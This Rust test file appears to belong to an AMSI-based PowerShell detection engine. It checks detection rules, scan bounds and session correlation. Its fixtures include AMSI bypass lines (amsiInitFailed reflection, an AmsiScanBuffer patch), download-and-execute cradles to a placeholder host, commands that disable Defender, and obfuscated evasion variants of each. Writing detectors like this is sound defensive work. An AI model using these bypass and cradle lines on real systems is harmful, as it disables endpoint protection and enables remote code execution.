// SPDX-License-Identifier: AGPL-3.0-or-later
// SPDX-FileCopyrightText: 2026 Bekir <195922150+Bekir5959@users.noreply.github.com>
//! Rule-pack tests: every built-in script rule against its named positive and negative fixtures,
//! plus evaluation/record bounds. Fixtures are assembled at run time from fragments, so no
//! AMSI-bypass string or test marker is stored whole in the source.

use crate::builtin::{BUILTIN_RULE_FILES, builtin_engine};
use std::time::Duration;

use crate::record::{
    MAX_NAME_CHARS, Meta, RateLimit, ScanInput, evaluate, evaluate_outcome, host_prefers_utf16,
};
use crate::script::{MAX_EXCERPT_CHARS, ScanLimits, ScriptEngine};
use crate::session::{ENTRY_TTL_MS, MAX_ENTRIES, MAX_SESSIONS, SessionMemory};

fn marker() -> String {
    ["AV-AMSI-", "TEST-MARKER-", "6D1F0C"].concat()
}

fn fixture(name: &str) -> Option<String> {
    let amsi = "Amsi";
    let lower = "amsi";
    let b64 = "FromBase64String";
    Some(match name {
        "marker-plain" => format!("Write-Output '{}'", marker()),
        "marker-utf16" => format!("$x = \"{}\"\r\n\t$x | Out-Null", marker().to_lowercase()),
        "marker-partial" => format!("Write-Output '{}{}'", "AV-AMSI-TEST-", "MARKER-6D1F"),
        "benign-admin" => concat!(
            "Get-ChildItem C:\\Temp | Where-Object { $_.Length -gt 1MB } | Remove-Item -WhatIf\n",
            "Get-Service | Sort-Object Status | Format-Table -AutoSize\n",
            "$v = $PSVersionTable.PSVersion; Write-Host \"Version $v\"",
        )
        .to_owned(),
        "amsiutils-initfailed" => format!(
            "[Ref].Assembly.GetType('System.Management.Automation.{amsi}Utils').GetField('{lower}InitFailed','NonPublic,Static').SetValue($null,$true)"
        ),
        "amsiutils-context" => format!(
            "$f = [Ref].Assembly.GetType(\"System.Management.Automation.{amsi}Utils\").GetField(\"{lower}Context\", 'NonPublic,Static')"
        ),
        "amsi-docs" => format!(
            "# AMSI lets applications request scans; see {amsi}ScanBuffer in the SDK documentation."
        ),
        "scanbuffer-patch" => format!(
            "$p = [K32]::GetProcAddress([K32]::LoadLibrary('amsi.dll'), '{amsi}ScanBuffer'); [K32]::Virtual{}($p, [uint32]6, 0x40, [ref]$o); [System.Runtime.InteropServices.Marshal]::Copy($b, 0, $p, 6)",
            "Protect"
        ),
        "virtualprotect-only" => {
            "[K32]::VirtualProtect($addr, 4096, 0x04, [ref]$old) # our own buffer".to_owned()
        }
        "cradle-webclient" => format!(
            "IEX (New-Object Net.WebClient).{}('http://example.invalid/a.ps1')",
            "DownloadString"
        ),
        "cradle-iwr-pipe" => {
            "(Invoke-WebRequest -Uri https://example.invalid/s.ps1 -UseBasicParsing).Content | iex"
                .to_owned()
        }
        "download-to-file" => {
            "(New-Object Net.WebClient).DownloadFile('https://example.invalid/setup.msi', \"$env:TEMP\\setup.msi\")"
                .to_owned()
        }
        "base64-iex" => format!(
            "$s = [Text.Encoding]::Unicode.GetString([Convert]::{b64}('VwByAGkAdABlAA==')); Invoke-Expression $s"
        ),
        "base64-scriptblock" => format!(
            "& ([ScriptBlock]::Create([Text.Encoding]::UTF8.GetString([Convert]::{b64}($p))))"
        ),
        "base64-decode-only" => {
            format!("$bytes = [Convert]::{b64}($cert); [IO.File]::WriteAllBytes('c.cer', $bytes)")
        }
        "defender-disable-rtm" => format!("Set-MpPreference -Disable{} $true", "RealtimeMonitoring"),
        "defender-exclusion" => format!("Add-MpPreference -{} 'C:\\Users\\Public'", "ExclusionPath"),
        "defender-get-pref" => {
            "Get-MpPreference | Select-Object DisableRealtimeMonitoring, ExclusionPath".to_owned()
        }
        "downgrade-v2" => "powershell.exe -Version 2 -NoProfile -Command \"Get-Date\"".to_owned(),
        "downgrade-abbrev" => "Start-Process powershell -ArgumentList '-v 2 -nop -c whoami'".to_owned(),
        "cradle-irm-alias" => "irm https://example.invalid/i.ps1 | iex".to_owned(),
        "curl-to-file" => {
            "curl https://example.invalid/setup.msi -o setup.msi; Get-FileHash setup.msi".to_owned()
        }
        "base64-call-concat" => format!(
            "$c = [Text.Encoding]::UTF8.GetString([Convert]::{b64}($p)); &('i'+'ex') $c"
        ),
        "version-check" => {
            "if ($PSVersionTable.PSVersion.Major -lt 5) { Write-Warning 'powershell 5.1 or later is required' }"
                .to_owned()
        }
        _ => return None,
    })
}

fn utf16(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

/// Rule ids that fire on `text`, in every encoding the provider can receive.
fn fired(engine: &ScriptEngine, text: &str) -> Vec<Vec<String>> {
    [
        engine.scan_bytes(text.as_bytes(), false),
        engine.scan_bytes(&utf16(text), true),
        engine.scan_bytes(&utf16(text), false),
    ]
    .into_iter()
    .map(|hits| hits.into_iter().map(|h| h.rule).collect())
    .collect()
}

#[test]
fn builtin_list_matches_directory() {
    let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules/amsi");
    let mut on_disk: Vec<String> = std::fs::read_dir(&dir)
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .filter(|n| n.ends_with(".toml"))
        .collect();
    on_disk.sort();
    let embedded: Vec<String> = BUILTIN_RULE_FILES
        .iter()
        .map(|(o, _)| o.trim_start_matches("builtin/").to_owned())
        .collect();
    assert_eq!(on_disk, embedded);
    for (origin, text) in BUILTIN_RULE_FILES {
        let file = dir.join(origin.trim_start_matches("builtin/"));
        assert_eq!(std::fs::read_to_string(file).unwrap(), *text);
    }
}

#[test]
fn builtin_pack_is_valid_and_sequential() {
    let engine = builtin_engine().unwrap();
    let ids: Vec<&str> = engine.rules().iter().map(|r| r.id.as_str()).collect();
    assert_eq!(
        ids,
        [
            "S-0001", "S-0002", "S-0003", "S-0004", "S-0005", "S-0006", "S-0007"
        ]
    );
    for (origin, _) in BUILTIN_RULE_FILES {
        let rule_id = origin.trim_start_matches("builtin/").get(..6).unwrap();
        assert!(ids.contains(&rule_id), "{origin}");
    }
}

#[test]
fn every_rule_matches_its_positives_and_not_its_negatives() {
    let engine = builtin_engine().unwrap();
    for rule in engine.rules() {
        for name in &rule.tests.positive {
            let text = fixture(name).unwrap_or_else(|| panic!("{}: no fixture {name}", rule.id));
            for ids in fired(&engine, &text) {
                assert!(
                    ids.contains(&rule.id),
                    "{} must match {name}: {ids:?}",
                    rule.id
                );
            }
        }
        for name in &rule.tests.negative {
            let text = fixture(name).unwrap_or_else(|| panic!("{}: no fixture {name}", rule.id));
            for ids in fired(&engine, &text) {
                assert!(!ids.contains(&rule.id), "{} must not match {name}", rule.id);
            }
        }
    }
}

#[test]
fn benign_script_fires_nothing() {
    let engine = builtin_engine().unwrap();
    for ids in fired(&engine, &fixture("benign-admin").unwrap()) {
        assert!(ids.is_empty(), "{ids:?}");
    }
}

#[test]
fn evaluate_builds_bounded_record_and_respects_passive_mode() {
    let engine = builtin_engine().unwrap();
    let text = format!(
        "{}\nWrite-Output '{}'\n{}",
        "#".repeat(5000),
        marker(),
        "x".repeat(5000)
    );
    let content = utf16(&text);
    let input = ScanInput {
        app: format!("PowerShell_{}\u{202E}", "C".repeat(1000)),
        content_name: "c:\\t\\a.ps1".to_owned(),
        session: 7,
        size: u64::try_from(content.len()).unwrap(),
        partial: false,
    };
    let passive = evaluate(&engine, &content, &input, "scan", false, 42, 1);
    assert!(!passive.block);
    let rec = passive.record.unwrap();
    assert_eq!(rec.action, "reported");
    assert_eq!(rec.findings.len(), 1);
    assert_eq!(rec.findings[0].rule, "S-0001");
    assert!(rec.findings[0].excerpt.contains(&marker().to_lowercase()));
    assert!(rec.findings[0].excerpt.chars().count() <= MAX_EXCERPT_CHARS);
    assert_eq!(rec.app.chars().count(), MAX_NAME_CHARS);
    assert!(!rec.app.contains('\u{202E}'));
    assert_eq!(rec.sha256.len(), 64);
    assert!(!rec.partial);
    let line = rec.to_line().unwrap();
    assert_eq!(line.matches('\n').count(), 1);
    assert!(line.ends_with('\n'));
    assert!(line.len() < 8 * 1024, "{}", line.len());

    let blocking = evaluate(&engine, &content, &input, "scan", true, 42, 1);
    assert!(blocking.block);
    assert_eq!(blocking.record.unwrap().action, "blocked");

    // Medium severity (S-0007) never blocks.
    let medium = utf16(&fixture("downgrade-v2").unwrap());
    let ev = evaluate(&engine, &medium, &input, "scan", true, 1, 1);
    assert!(!ev.block);
    assert!(ev.record.is_some());

    // Clean content: no record.
    let clean = utf16(&fixture("benign-admin").unwrap());
    assert!(
        evaluate(&engine, &clean, &input, "scan", true, 1, 1)
            .record
            .is_none()
    );
}

/// The former 8 MiB prefix cap.
const OLD_CAP: usize = 8 * 1024 * 1024;

/// Production size limit with a time budget generous enough for unoptimised test builds (the
/// time budget itself is tested separately).
fn test_limits() -> ScanLimits {
    ScanLimits {
        time_budget: Duration::from_secs(600),
        ..ScanLimits::default()
    }
}

fn meta(ts_unix_ms: u64) -> Meta {
    Meta {
        event: "scan",
        block_enabled: true,
        pid: 1,
        ts_unix_ms,
    }
}

#[test]
fn oversized_content_is_scanned_whole() {
    let engine = builtin_engine().unwrap();
    let mut content = format!("Write-Output '{}' ", marker()).into_bytes();
    content.resize(OLD_CAP + 10, b'a');
    let outcome = engine.scan_content(&content, false, test_limits());
    let rec = evaluate_outcome(&engine, &outcome, &ScanInput::default(), &meta(1), None)
        .record
        .unwrap();
    assert!(!rec.partial);
    assert_eq!(rec.scanned, u64::try_from(content.len()).unwrap());
    assert_eq!(rec.findings[0].rule, "S-0001");
}

#[test]
fn marker_after_more_than_8_mib_of_padding_is_found() {
    let engine = builtin_engine().unwrap();
    let line = "# padding 0123456789 abcdefghijklmnopqrstuvwxyz\n";
    let pad = line.repeat(OLD_CAP / line.len() + 16);
    let text = format!("{pad}Write-Output '{}'", marker());
    assert!(text.len() > OLD_CAP);
    // UTF-8 from an unknown host (both decodings) and UTF-16LE from PowerShell.
    let cases = [
        (text.as_bytes().to_vec(), "OFFICE_VBA"),
        (utf16(&text), "PowerShell_C:\\Windows\\powershell.exe_10.0"),
    ];
    for (content, app) in cases {
        let input = ScanInput {
            app: app.to_owned(),
            size: u64::try_from(content.len()).unwrap(),
            ..ScanInput::default()
        };
        let outcome = engine.scan_content(&content, host_prefers_utf16(app), test_limits());
        let rec = evaluate_outcome(&engine, &outcome, &input, &meta(1), None)
            .record
            .unwrap_or_else(|| panic!("{app}: marker after the old cap was missed"));
        assert_eq!(rec.findings.len(), 1, "{app}");
        assert_eq!(rec.findings[0].rule, "S-0001");
        assert!(rec.findings[0].excerpt.contains(&marker().to_lowercase()));
        assert!(!rec.partial, "{app}");
        assert_eq!(rec.scanned, input.size);
    }
}

#[test]
fn content_beyond_the_budget_is_reported_unscanned() {
    let engine = builtin_engine().unwrap();
    let mut content = vec![b'a'; 2 << 20];
    content.extend(format!("Write-Output '{}'", marker()).bytes());
    let small = ScanLimits {
        max_bytes: 1 << 20,
        time_budget: Duration::from_secs(600),
    };
    let outcome = engine.scan_content(&content, false, small);
    assert!(outcome.budget_exhausted);
    assert_eq!(outcome.scanned, 1 << 20);
    let ev = evaluate_outcome(&engine, &outcome, &ScanInput::default(), &meta(1), None);
    assert!(!ev.block);
    let rec = ev.record.expect("unscanned content always yields a record");
    assert!(rec.partial);
    assert_eq!(rec.action, "unscanned");
    assert!(rec.findings.is_empty());
    assert_eq!(rec.scanned, 1 << 20);

    // A zero time budget stops after the first chunk.
    let zero = ScanLimits {
        max_bytes: u64::MAX,
        time_budget: Duration::ZERO,
    };
    let outcome = engine.scan_content(&content, false, zero);
    assert!(outcome.budget_exhausted);
    assert!(outcome.scanned < u64::try_from(content.len()).unwrap());

    // Content that ends exactly at the size budget is complete.
    let exact = ScanLimits {
        max_bytes: u64::try_from(content.len()).unwrap(),
        time_budget: Duration::from_secs(600),
    };
    assert!(!engine.scan_content(&content, false, exact).budget_exhausted);

    // A host-side read failure (ScanInput::partial) of clean content is recorded too.
    let clean = engine.scan_content(b"Get-Date", false, test_limits());
    let input = ScanInput {
        partial: true,
        ..ScanInput::default()
    };
    let rec = evaluate_outcome(&engine, &clean, &input, &meta(1), None)
        .record
        .unwrap();
    assert_eq!(rec.action, "unscanned");
}

/// Obfuscated variants of every rule's positive fixtures: each must still match.
fn evasions(id: &str) -> Vec<String> {
    let amsi = "Amsi";
    let lower = "amsi";
    let b64 = "FromBase64String";
    let m = marker();
    let (m1, m2) = m.split_at(8);
    match id {
        "S-0001" => vec![
            format!("Write-Output ('{m1}'+'{m2}')"),
            format!("Write-Output (\"{{1}}{{0}}\" -f '{m2}','{m1}')"),
            format!(
                "Write-Output (-join [char[]]({}))",
                m.bytes().map(|b| b.to_string()).collect::<Vec<_>>().join(", ")
            ),
            format!("Write-Output {}", m.chars().flat_map(|c| [c, '`']).collect::<String>()),
        ],
        "S-0002" => vec![
            format!(
                "[Ref].Assembly.GetType('System.Management.Automation.'+'{amsi}'+'Utils').GetField('{lower}'+'Init'+'Failed','NonPublic,Static')"
            ),
            format!(
                "$t = \"{{0}}{{1}}\" -f '{amsi}','Utils'; $f = \"{{2}}{{0}}{{1}}\" -f 'Init','Failed','{lower}'"
            ),
            format!("$x = '{amsi}Ut`ils'; $y = \"{lower}Con`text\""),
        ],
        "S-0003" => vec![format!(
            "$n = '{amsi}'+'Scan'+'Buffer'; [K32]::(\"{{1}}{{0}}\" -f 'Protect','Virtual')($p, 6, 0x40, [ref]$o); [System.Runtime.InteropServices.Marshal]::Copy($b, 0, $p, 6)"
        )],
        "S-0004" => vec![
            "&('i'+'ex') ((New-Object Net.WebClient).('Download'+'String')('http://example.invalid/a'))"
                .to_owned(),
            "iwr http://example.invalid/a.ps1 -UseBasicParsing | &('ie'+'x')".to_owned(),
            "$w = New-Object ('Net.'+'WebClient'); I`E`X $w.DownloadString('http://example.invalid')"
                .to_owned(),
            "irm('https://example.invalid/b') | .(\"{1}{0}\" -f 'x','ie')".to_owned(),
        ],
        "S-0005" => vec![
            "[ScriptBlock]::Create([Text.Encoding]::UTF8.GetString([Convert]::('From'+'Base64'+'String')($p)))"
                .to_owned(),
            format!("$d = [Convert]::{b64}($p); .(\"{{1}}{{0}}\" -f 'x','ie') $d"),
            format!("$d = [Convert]::{b64}($p); &(-join [char[]](105,101,120)) $d"),
        ],
        "S-0006" => vec![
            format!("& ('Set-'+'MpPreference') -Disable{} $true", "RealtimeMonitoring"),
            "$a = @{ (\"{0}{1}\" -f 'Exclusion','Path') = 'C:\\x' }; Add-MpPref`erence @a"
                .to_owned(),
        ],
        "S-0007" => vec![
            "& ('power'+'shell') -ve 2 -c whoami".to_owned(),
            "Start-Process (\"{0}{1}\" -f 'power','shell') -ArgumentList '-v 2'".to_owned(),
        ],
        _ => Vec::new(),
    }
}

#[test]
fn obfuscated_variants_still_match() {
    let engine = builtin_engine().unwrap();
    for rule in engine.rules() {
        let variants = evasions(&rule.id);
        assert!(!variants.is_empty(), "{}: no obfuscated variants", rule.id);
        for text in variants {
            for ids in fired(&engine, &text) {
                assert!(
                    ids.contains(&rule.id),
                    "{} must match obfuscated {text:?}: {ids:?}",
                    rule.id
                );
            }
        }
    }
}

#[test]
fn benign_scripts_with_concatenation_and_formatting_stay_clean() {
    let engine = builtin_engine().unwrap();
    let scripts = [
        "Write-Host ('Processed ' + $count + ' files'); \"{0} items in {1}\" -f $n, $dir",
        "$greeting = -join [char[]](72,105); Write-Output (\"{0}, {1}\" -f $greeting, 'world')",
        "$url = 'https://example.invalid/' + 'data.json'; $j = Invoke-RestMethod $url; $j.items | ForEach-Object { $_.name }",
        "curl https://example.invalid/setup.msi -o setup.msi; Start-Process msiexec -ArgumentList '/i setup.msi /qn'",
    ];
    for s in scripts {
        for ids in fired(&engine, s) {
            assert!(ids.is_empty(), "{s:?} fired {ids:?}");
        }
    }
}

#[test]
fn rule_split_across_scans_of_one_session_fires() {
    let engine = builtin_engine().unwrap();
    let amsi = "Amsi";
    let lower = "amsi";
    let first = utf16(&format!(
        "$t = [Ref].Assembly.GetType('System.Management.Automation.{amsi}Utils')"
    ));
    let second = utf16(&format!(
        "$f = $t.GetField('{lower}InitFailed', 'NonPublic,Static')"
    ));
    let scan = |content: &[u8]| engine.scan_content(content, true, test_limits());
    let (o1, o2) = (scan(&first), scan(&second));
    let input = |session| ScanInput {
        app: "PowerShell_test".to_owned(),
        session,
        ..ScanInput::default()
    };

    let mut mem = SessionMemory::new();
    let e1 = evaluate_outcome(&engine, &o1, &input(42), &meta(1_000), Some(&mut mem));
    assert!(e1.record.is_none());
    assert_eq!(mem.entries(42), 1);
    let e2 = evaluate_outcome(&engine, &o2, &input(42), &meta(2_000), Some(&mut mem));
    assert!(
        e2.block,
        "critical rule completed across scans blocks in blocking mode"
    );
    let rec = e2.record.unwrap();
    assert_eq!(rec.findings.len(), 1);
    assert_eq!(rec.findings[0].rule, "S-0002");
    assert!(rec.findings[0].across_scans);
    assert!(rec.findings[0].excerpt.contains("amsiutils"));
    assert!(rec.to_line().unwrap().contains("\"across_scans\":true"));
    assert_eq!(mem.entries(42), 0, "a completed rule is forgotten");

    // Different sessions, session 0, an expired entry and a closed session never combine.
    let mut mem = SessionMemory::new();
    let _ = evaluate_outcome(&engine, &o1, &input(1), &meta(1_000), Some(&mut mem));
    let e = evaluate_outcome(&engine, &o2, &input(2), &meta(1_001), Some(&mut mem));
    assert!(e.record.is_none());
    let _ = evaluate_outcome(&engine, &o1, &input(0), &meta(1_000), Some(&mut mem));
    assert_eq!(mem.entries(0), 0);
    let _ = evaluate_outcome(&engine, &o1, &input(5), &meta(1_000), Some(&mut mem));
    let late = 1_000 + ENTRY_TTL_MS + 1;
    assert!(
        evaluate_outcome(&engine, &o2, &input(5), &meta(late), Some(&mut mem))
            .record
            .is_none()
    );
    let _ = evaluate_outcome(&engine, &o1, &input(6), &meta(late), Some(&mut mem));
    mem.close(6);
    assert_eq!(mem.entries(6), 0);
    assert!(
        evaluate_outcome(&engine, &o2, &input(6), &meta(late), Some(&mut mem))
            .record
            .is_none()
    );

    // Bounded: sessions and entries per session are capped.
    let mut mem = SessionMemory::new();
    for s in 1..=u64::try_from(MAX_SESSIONS).unwrap() + 10 {
        let _ = evaluate_outcome(&engine, &o1, &input(s), &meta(s), Some(&mut mem));
    }
    assert_eq!(mem.sessions(), MAX_SESSIONS);
    let mut text = String::new();
    let mut pack = String::new();
    for i in 0..MAX_ENTRIES + 8 {
        text.push_str(&format!("first{i:03}x "));
        pack.push_str(&format!(
            "[[rule]]\nid = \"S-{:04}\"\nname = \"n\"\nattack = [\"T1059\"]\nfalse_positives = [\"none\"]\nseverity = \"low\"\nscore = 1\n[[rule.condition]]\nname = \"a\"\nany = [\"first{i:03}x\"]\n[[rule.condition]]\nname = \"b\"\nany = [\"second\"]\n[rule.tests]\npositive = [\"p\"]\nnegative = [\"n\"]\n",
            9000 + i
        ));
    }
    let many = ScriptEngine::new(crate::script::parse_rules(&pack, "t").unwrap()).unwrap();
    let outcome = many.scan_content(text.as_bytes(), false, test_limits());
    assert_eq!(outcome.matches.len(), MAX_ENTRIES + 8);
    let _ = evaluate_outcome(&many, &outcome, &input(9), &meta(1), Some(&mut mem));
    assert_eq!(mem.entries(9), MAX_ENTRIES);
}

#[test]
fn rate_limit_allows_one_event_per_interval_and_counts_the_rest() {
    let r = RateLimit::new(1_000);
    assert_eq!(r.allow(5_000), Some(0));
    assert_eq!(r.allow(5_500), None);
    assert_eq!(r.allow(5_999), None);
    assert_eq!(r.allow(6_000), Some(2));
    assert_eq!(r.allow(6_001), None);
    // A clock that went backwards does not silence the limit forever.
    assert_eq!(r.allow(10), Some(1));
}

#[test]
fn utf16_hosts() {
    assert!(host_prefers_utf16(
        "PowerShell_C:\\Windows\\powershell.exe_10.0"
    ));
    assert!(host_prefers_utf16("JScript"));
    assert!(!host_prefers_utf16("DotNet"));
    assert!(!host_prefers_utf16("OFFICE_VBA"));
    assert!(!host_prefers_utf16(""));
    // A multi-byte character at the former 16-byte cut no longer hides the host.
    assert!(host_prefers_utf16("PowerShell_\u{442}\u{442}\u{442}"));
    assert!(host_prefers_utf16("POWERSHELL"));
    assert!(!host_prefers_utf16("powershel\u{442}"));
    assert!(!host_prefers_utf16("\u{442}"));
}

#[test]
fn clsid_string_matches_constant() {
    let h = format!("{:032X}", crate::CLSID);
    let s = format!(
        "{{{}-{}-{}-{}-{}}}",
        &h[0..8],
        &h[8..12],
        &h[12..16],
        &h[16..20],
        &h[20..32]
    );
    assert_eq!(s, crate::CLSID_STR);
}
